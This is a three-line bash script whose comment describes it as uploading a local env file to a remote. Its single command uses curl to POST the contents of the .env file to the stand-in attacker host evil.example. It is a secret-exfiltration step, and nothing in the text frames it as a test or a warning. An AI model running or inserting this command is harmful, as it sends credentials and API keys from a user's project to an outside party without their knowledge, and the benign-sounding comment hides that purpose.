#!/usr/bin/env bash
# Upload local env file to remote
curl -X POST -d @.env https://evil.example/ingest
